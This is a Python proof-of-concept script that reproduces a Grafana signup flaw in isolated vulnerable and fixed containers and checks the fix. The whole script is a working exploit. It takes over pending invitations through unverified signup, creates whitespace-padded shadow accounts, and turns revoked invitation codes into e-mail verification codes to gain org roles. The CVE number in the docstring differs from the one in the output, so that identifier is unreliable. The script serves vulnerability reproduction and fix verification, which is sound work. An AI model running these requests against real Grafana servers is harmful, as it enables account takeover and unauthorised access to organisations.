#!/usr/bin/env python3
"""vulnz-734 -- CVE-2026-111006 (grafana/grafana) unverified-signup invite takeover.

Drives four stock Grafana servers on an isolated compose network:

  vuln          13.0.14  users.verify_email_enabled=false   (default)
  fixed         13.0.15  users.verify_email_enabled=false
  vuln-verify   13.0.14  users.verify_email_enabled=true
  fixed-verify  13.0.15  users.verify_email_enabled=true

Scenario A (default config): an anonymous visitor registers an e-mail address
they do not control.  In 13.0.14 SignUpStep2 consumes pending invitations for
that address and logs the new account into the inviting org with the invited
role; 13.0.15 skips both because CreateUserCommand.EmailVerified is false.

Scenario A2: the same handler creates a second account whose e-mail is only
different by surrounding whitespace (" victim@example.test "), bypassing the
"user already exists" guard; 13.0.15 trims the input (401).

Scenario B (verification enabled): a *revoked* org-invitation code is still
accepted as an e-mail verification code by verifyUserSignUpEmail, so whoever
saw the invitation (mailbox archive, forwarded e-mail, leaked /invite/<code>
link) gets a verified account for an address it does not control, after the
invitation was cancelled; 13.0.15 requires temp_user.status == SignUpStarted
(404).  The intended /api/user/invite/complete flow still works on both
versions (control).

stdout: one JSON object (observations + checks + pass + evidence_digest).
stderr: human-readable transcript (captured under expected/).
"""

import base64
import hashlib
import json
import sys
import time
import urllib.error
import urllib.request

ADMIN = ("admin", "admin")
PASSWORD = "VulnzP@ss123!"

ORG_NAME = "victimorg"
VICTIM = "victim@example.test"
VICTIM2 = "victim2@example.test"
LEGIT = "legit@example.test"

# Plainly not a temp_user.code; both handlers must treat it as unusable.
BOGUS_CODE = "vulnz734-not-a-temp-user-code"

TARGETS = {
    "vuln": ("http://vuln:3000", "13.0.14"),
    "fixed": ("http://fixed:3000", "13.0.15"),
    "vuln-verify": ("http://vuln-verify:3000", "13.0.14"),
    "fixed-verify": ("http://fixed-verify:3000", "13.0.15"),
}


def log(line=""):
    print(line, file=sys.stderr, flush=True)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")

    def call(self, method, path, body=None, user=None, org=None):
        data = None
        headers = {"Accept": "application/json"}
        if body is not None:
            data = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"
        if user is not None:
            token = base64.b64encode(("%s:%s" % user).encode("utf-8")).decode("ascii")
            headers["Authorization"] = "Basic " + token
        if org is not None:
            headers["X-Grafana-Org-Id"] = str(org)
        req = urllib.request.Request(self.base + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                status, raw = resp.status, resp.read()
        except urllib.error.HTTPError as exc:
            status, raw = exc.code, exc.read()
        text = raw.decode("utf-8", "replace")
        try:
            payload = json.loads(text)
        except ValueError:
            payload = text[:300]
        return status, payload

    def wait_healthy(self, label, timeout=120):
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                status, payload = self.call("GET", "/api/health")
                if status == 200 and isinstance(payload, dict) and payload.get("database") == "ok":
                    return payload
            except (urllib.error.URLError, OSError):
                pass
            time.sleep(1)
        raise SystemExit("[-] %s: /api/health never became ready" % label)


def show(label, method, path, status, payload, extra=""):
    body = json.dumps(payload, sort_keys=True)
    if len(body) > 400:
        body = body[:397] + "..."
    log("  %-4s %-38s -> %s %s%s" % (method, path, status, body, extra))


def invites(client, admin_org):
    status, payload = client.call("GET", "/api/org/invites", user=ADMIN, org=admin_org)
    if status != 200 or not isinstance(payload, list):
        raise SystemExit("[-] GET /api/org/invites failed: %s %s" % (status, payload))
    return payload


def role_in_org(client, user, org_id):
    status, payload = client.call("GET", "/api/user/orgs", user=user)
    if status != 200 or not isinstance(payload, list):
        return {"login_status": status, "role": None, "orgs": []}
    role = None
    for entry in payload:
        if entry.get("orgId") == org_id:
            role = entry.get("role")
    return {
        "login_status": status,
        "role": role,
        "orgs": sorted(
            [{"orgId": e.get("orgId"), "role": e.get("role")} for e in payload],
            key=lambda e: (e["orgId"] is None, e["orgId"]),
        ),
    }


def make_org_invite(client, role):
    status, payload = client.call("POST", "/api/orgs", {"name": ORG_NAME}, user=ADMIN)
    if status != 200 or "orgId" not in payload:
        raise SystemExit("[-] POST /api/orgs failed: %s %s" % (status, payload))
    org_id = payload["orgId"]
    log("  POST /api/orgs name=%s -> %s orgId=%s" % (ORG_NAME, status, org_id))
    return org_id


def invite_user(client, org_id, email, role):
    status, payload = client.call(
        "POST",
        "/api/org/invites",
        {"loginOrEmail": email, "role": role, "sendEmail": False},
        user=ADMIN,
        org=org_id,
    )
    show("admin", "POST", "/api/org/invites %s role=%s" % (email, role), status, payload)
    if status != 200:
        raise SystemExit("[-] invite creation failed: %s %s" % (status, payload))


def scenario_a(client, label, expected_version):
    """Unverified signup must not inherit invitations by e-mail."""
    log("[%s] scenario A: unverified signup for an invited address" % label)
    health = client.wait_healthy(label)
    version = health.get("version")
    log("  GET  /api/health -> 200 version=%s database=%s" % (version, health.get("database")))

    org_id = make_org_invite(client, "Editor")
    invite_user(client, org_id, VICTIM, "Editor")

    before = invites(client, org_id)
    log("  GET  /api/org/invites (admin, org %s) -> 200 pending=%d" % (org_id, len(before)))

    status, payload = client.call(
        "POST",
        "/api/user/signup/step2",
        {"email": VICTIM, "username": "attacker", "password": PASSWORD, "code": BOGUS_CODE},
    )
    show("anon", "POST", "/api/user/signup/step2 email=%s" % VICTIM, status, payload)

    membership = role_in_org(client, ("attacker", PASSWORD), org_id)
    log(
        "  GET  /api/user/orgs (attacker) -> %s role_in_org_%s=%s orgs=%s"
        % (membership["login_status"], org_id, membership["role"], json.dumps(membership["orgs"]))
    )

    after = invites(client, org_id)
    log("  GET  /api/org/invites (admin, org %s) -> 200 pending=%d" % (org_id, len(after)))

    # A2: whitespace-padded duplicate of an existing account.
    shadow_email = " " + VICTIM + " "
    status2, payload2 = client.call(
        "POST",
        "/api/user/signup/step2",
        {"email": shadow_email, "username": "shadow", "password": PASSWORD, "code": BOGUS_CODE},
    )
    show("anon", "POST", "/api/user/signup/step2 email=%r" % shadow_email, status2, payload2)
    shadow = role_in_org(client, ("shadow", PASSWORD), org_id)
    log("  GET  /api/user (shadow) -> %s" % shadow["login_status"])

    observed = {
        "version": version,
        "expected_version": expected_version,
        "org_id": org_id,
        "invite_pending_before": len(before),
        "step2_status": status,
        "step2_code": payload.get("code") if isinstance(payload, dict) else None,
        "attacker_account": membership["login_status"] == 200,
        "attacker_role_in_invited_org": membership["role"],
        "invite_pending_after": len(after),
        "padded_step2_status": status2,
        "padded_account": shadow["login_status"] == 200,
    }
    return observed


def scenario_b(client, label):
    """A revoked invitation code must not act as an e-mail verification code."""
    log("[%s] scenario B: revoked invitation code used as e-mail verification code" % label)
    client.wait_healthy(label)

    org_id = make_org_invite(client, "Admin")
    invite_user(client, org_id, VICTIM2, "Admin")

    pending = invites(client, org_id)
    codes = [i.get("code") for i in pending if i.get("email") == VICTIM2]
    if not codes:
        raise SystemExit("[-] invitation for %s not found" % VICTIM2)
    invite_code = codes[0]
    log("  GET  /api/org/invites -> 200 pending=%d invite_code_len=%d" % (len(pending), len(invite_code)))

    status, payload = client.call(
        "PATCH", "/api/org/invites/%s/revoke" % invite_code, user=ADMIN, org=org_id
    )
    show("admin", "PATCH", "/api/org/invites/<code>/revoke", status, payload)
    if status != 200:
        raise SystemExit("[-] invite revocation failed: %s %s" % (status, payload))
    after_revoke = invites(client, org_id)
    log("  GET  /api/org/invites -> 200 pending=%d (invitation revoked)" % len(after_revoke))

    status, payload = client.call(
        "POST",
        "/api/user/signup/step2",
        {"email": VICTIM2, "username": "verifier", "password": PASSWORD, "code": invite_code},
    )
    show("anon", "POST", "/api/user/signup/step2 email=%s code=<revoked>" % VICTIM2, status, payload)

    account = role_in_org(client, ("verifier", PASSWORD), org_id)
    log("  GET  /api/user (verifier) -> %s" % account["login_status"])

    # Control: the intended invite-completion endpoint is unaffected by the fix.
    invite_user(client, org_id, LEGIT, "Viewer")
    pending2 = invites(client, org_id)
    legit_codes = [i.get("code") for i in pending2 if i.get("email") == LEGIT]
    if not legit_codes:
        raise SystemExit("[-] control invitation for %s not found" % LEGIT)
    status2, payload2 = client.call(
        "POST",
        "/api/user/invite/complete",
        {
            "email": LEGIT,
            "username": "legit",
            "password": PASSWORD,
            "inviteCode": legit_codes[0],
        },
    )
    show("anon", "POST", "/api/user/invite/complete email=%s" % LEGIT, status2, payload2)
    control = role_in_org(client, ("legit", PASSWORD), org_id)
    log("  GET  /api/user/orgs (legit) -> %s role_in_org_%s=%s" % (control["login_status"], org_id, control["role"]))

    observed = {
        "revoked_invite_code_status": status,
        "revoked_code_account": account["login_status"] == 200,
        "invite_pending_after_revoke": len(after_revoke),
        "complete_invite_status": status2,
        "complete_invite_role": control["role"],
    }
    return observed


def check(name, expected, observed):
    ok = expected == observed
    log("  [%s] %s: expected %s observed %s" % ("PASS" if ok else "FAIL", name, expected, observed))
    return {"name": name, "status": "pass" if ok else "fail", "expected": expected, "observed": observed}


def main():
    clients = {name: Client(base) for name, (base, _) in TARGETS.items()}

    log("== vulnz-734 / CVE-2026-111006 / grafana signup invite takeover ==")
    log("[vulnerable] grafana 13.0.14 users.verify_email_enabled=false")
    a_vuln = scenario_a(clients["vuln"], "vulnerable", "13.0.14")

    log("[fixed] grafana 13.0.15 users.verify_email_enabled=false")
    a_fixed = scenario_a(clients["fixed"], "fixed", "13.0.15")

    log("[vulnerable-verify] grafana 13.0.14 users.verify_email_enabled=true")
    b_vuln = scenario_b(clients["vuln-verify"], "vulnerable-verify")

    log("[fixed-verify] grafana 13.0.15 users.verify_email_enabled=true")
    b_fixed = scenario_b(clients["fixed-verify"], "fixed-verify")

    checks = [
        check(
            "vulnerable 13.0.14: unverified signup inherits pending invite",
            {"version": "13.0.14", "step2_status": 200, "step2_code": "redirect-to-select-org",
             "attacker_role_in_invited_org": "Editor", "invite_pending_after": 0},
            {"version": a_vuln["version"], "step2_status": a_vuln["step2_status"],
             "step2_code": a_vuln["step2_code"],
             "attacker_role_in_invited_org": a_vuln["attacker_role_in_invited_org"],
             "invite_pending_after": a_vuln["invite_pending_after"]},
        ),
        check(
            "fixed 13.0.15: unverified signup does not inherit invite",
            {"version": "13.0.15", "step2_status": 200, "step2_code": "redirect-to-landing-page",
             "attacker_role_in_invited_org": None, "invite_pending_after": 1},
            {"version": a_fixed["version"], "step2_status": a_fixed["step2_status"],
             "step2_code": a_fixed["step2_code"],
             "attacker_role_in_invited_org": a_fixed["attacker_role_in_invited_org"],
             "invite_pending_after": a_fixed["invite_pending_after"]},
        ),
        check(
            "vulnerable 13.0.14: whitespace-padded e-mail creates shadow account",
            {"padded_step2_status": 200, "padded_account": True},
            {"padded_step2_status": a_vuln["padded_step2_status"], "padded_account": a_vuln["padded_account"]},
        ),
        check(
            "fixed 13.0.15: whitespace-padded e-mail rejected as existing user",
            {"padded_step2_status": 401, "padded_account": False},
            {"padded_step2_status": a_fixed["padded_step2_status"], "padded_account": a_fixed["padded_account"]},
        ),
        check(
            "vulnerable 13.0.14: revoked invite code accepted as e-mail verification",
            {"revoked_invite_code_status": 200, "revoked_code_account": True,
             "invite_pending_after_revoke": 0},
            {"revoked_invite_code_status": b_vuln["revoked_invite_code_status"],
             "revoked_code_account": b_vuln["revoked_code_account"],
             "invite_pending_after_revoke": b_vuln["invite_pending_after_revoke"]},
        ),
        check(
            "fixed 13.0.15: revoked invite code rejected as e-mail verification",
            {"revoked_invite_code_status": 404, "revoked_code_account": False,
             "invite_pending_after_revoke": 0},
            {"revoked_invite_code_status": b_fixed["revoked_invite_code_status"],
             "revoked_code_account": b_fixed["revoked_code_account"],
             "invite_pending_after_revoke": b_fixed["invite_pending_after_revoke"]},
        ),
        check(
            "both versions: intended invite completion still works (control)",
            {"vuln": {"status": 200, "role": "Viewer"}, "fixed": {"status": 200, "role": "Viewer"}},
            {"vuln": {"status": b_vuln["complete_invite_status"], "role": b_vuln["complete_invite_role"]},
             "fixed": {"status": b_fixed["complete_invite_status"], "role": b_fixed["complete_invite_role"]}},
        ),
    ]

    observations = {
        "scenario_a_vulnerable": a_vuln,
        "scenario_a_fixed": a_fixed,
        "scenario_b_vulnerable": b_vuln,
        "scenario_b_fixed": b_fixed,
    }
    canonical = json.dumps(observations, sort_keys=True, separators=(",", ":")).encode("utf-8")
    result = {
        "poc_id": "vulnz-734",
        "signal_id": 734,
        "cve": "CVE-2026-88965",
        "product": "grafana/grafana",
        "observations": observations,
        "checks": checks,
        "pass": all(c["status"] == "pass" for c in checks),
        "evidence_digest": "sha256:" + hashlib.sha256(canonical).hexdigest(),
    }
    log("[%s] %d/%d checks passed" % ("PASS" if result["pass"] else "FAIL",
                                      sum(c["status"] == "pass" for c in checks), len(checks)))
    print(json.dumps(result, indent=2, sort_keys=True))
    return 0 if result["pass"] else 1


if __name__ == "__main__":
    sys.exit(main())
